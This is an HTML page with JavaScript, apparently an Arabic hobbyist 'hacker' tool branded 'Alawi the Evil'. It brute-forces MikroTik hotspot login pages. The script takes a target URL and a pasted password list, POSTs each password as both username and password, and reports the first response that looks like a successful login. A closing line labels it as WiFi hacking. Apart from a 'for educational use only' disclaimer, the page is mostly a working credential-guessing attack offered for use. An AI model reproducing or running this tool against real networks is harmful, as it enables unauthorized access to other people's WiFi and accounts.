<!DOCTYPE html>
<html dir="rtl" lang="ar">
<head>
  <meta charset="UTF-8" />
  <title>علاوي الشرير - Mikrotik Tool</title>
  <style>
    body {
      margin: 0;
      padding: 0;
      background: black;
      color: lime;
      font-family: monospace;
      overflow: hidden;
    }

    #matrixCanvas {
      position: fixed;
      top: 0;
      left: 0;
      z-index: -1;
    }

    .container {
      padding: 20px;
      text-align: center;
    }

    textarea, input, button {
      background-color: black;
      color: lime;
      border: 1px solid lime;
      padding: 8px;
      margin: 4px;
    }

    #log {
      white-space: pre-wrap;
      text-align: left;
      max-height: 300px;
      overflow-y: auto;
      border: 1px solid lime;
      padding: 10px;
      margin-top: 10px;
    }

    .scary {
      animation: flash 0.2s infinite alternate;
      color: red;
      font-size: 28px;
    }

    @keyframes flash {
      0% { color: red; }
      100% { color: yellow; }
    }

    .scaryText {
      font-size: 24px;
      color: red;
      animation: flicker 1s infinite alternate;
      font-weight: bold;
      text-shadow: 0 0 10px red, 0 0 20px yellow;
    }

    .hackerQuote {
      color: lime;
      font-size: 18px;
      animation: typing 4s steps(40, end), blink 0.7s step-end infinite alternate;
      white-space: nowrap;
      overflow: hidden;
      border-right: 2px solid lime;
      width: fit-content;
      margin: 0 auto;
      margin-top: 10px;
      font-family: monospace;
    }

    @keyframes flicker {
      0% { opacity: 1; text-shadow: 0 0 5px red; }
      100% { opacity: 0.3; text-shadow: 0 0 20px yellow; }
    }

    @keyframes typing {
      from { width: 0 }
      to { width: 100% }
    }

    @keyframes blink {
      50% { border-color: transparent }
    }

    footer {
      margin-top: 20px;
      font-size: 14px;
      color: lime;
    }

    a {
      color: aqua;
      text-decoration: none;
    }

    a:hover {
      text-decoration: underline;
    }
  </style>
</head>
<body>
  <canvas id="matrixCanvas"></canvas>

  <div id="intro" style="text-align:center; margin-top:20px;">
    <h2 class="scaryText">☠تطوير: علاوي الشرير☠</h2>
    <h3 class="scaryText">🔥 النسخة الخاصة 🔥</h3>
    <p class="hackerQuote">الهكر الحقيقي لا يبحث عن الفوضى... بل يكشف الحقيقة!</p>
  </div>

  <div class="container">
    <h1>علاوي الشرير</h1>
    <p>أداة تجريبية لتجربة تسجيل الدخول (للاستخدام التعليمي فقط)</p>

    <label>الرابط:</label><br />
    <input id="url" size="60" placeholder="http://10.5.50.1/login" /><br />

    <label>قائمة الباسوردات:</label><br />
    <textarea id="passwords" rows="6" cols="60"></textarea><br />

    <label>قائمة البروكسي (اختياري):</label><br />
    <textarea id="proxies" rows="3" cols="60"></textarea><br />

    <button onclick="start()">ابدأ</button>

    <div id="log"></div>

    <footer>
      <p>جميع الحقوق محفوظة لـ علاوي الشرير</p>
    </footer>
  </div>

  <script>
    const canvas = document.getElementById("matrixCanvas");
    const ctx = canvas.getContext("2d");
    canvas.height = window.innerHeight;
    canvas.width = window.innerWidth;
    const letters = "010101101011100110100001101";
    const fontSize = 14;
    const columns = canvas.width / fontSize;
    const drops = Array.from({ length: columns }, () => 1);

    function drawMatrix() {
      ctx.fillStyle = "rgba(0, 0, 0, 0.1)";
      ctx.fillRect(0, 0, canvas.width, canvas.height);
      ctx.fillStyle = "#0f0";
      ctx.font = fontSize + "px monospace";
      for (let i = 0; i < drops.length; i++) {
        const text = letters[Math.floor(Math.random() * letters.length)];
        ctx.fillText(text, i * fontSize, drops[i] * fontSize);
        if (drops[i] * fontSize > canvas.height && Math.random() > 0.975) {
          drops[i] = 0;
        }
        drops[i]++;
      }
    }
    setInterval(drawMatrix, 33);

    function log(msg) {
      const logDiv = document.getElementById("log");
      logDiv.innerText += msg + "\n";
      logDiv.scrollTop = logDiv.scrollHeight;
    }

    async function delay(ms) {
      return new Promise(res => setTimeout(res, ms));
    }

    async function start() {
      const url = document.getElementById("url").value;
      const passwords = document
        .getElementById("passwords").value
        .trim().split("\n")
        .map(p => p.trim()).filter(p => p);

      document.getElementById("log").innerText = "";

      for (let password of passwords) {
        try {
          const response = await fetch(url, {
            method: "POST",
            headers: {
              "Content-Type": "application/x-www-form-urlencoded"
            },
            body: `username=${encodeURIComponent(password)}&password=${encodeURIComponent(password)}`
          });

          const text = await response.text();

          if (text.includes("logout") || !text.includes("invalid")) {
            log(`[+] نجاح: ${password}`);
            return;
          } else {
            log(`[-] فشل: ${password}`);
          }
        } catch (err) {
          log(`[!] خطأ: ${err.message}`);
        }

        await delay(200);
      }

      log("انتهى الفحص.");
    }
  </script>
</body>
</html># -2
اختراق وايفاي علاوي الشرير 
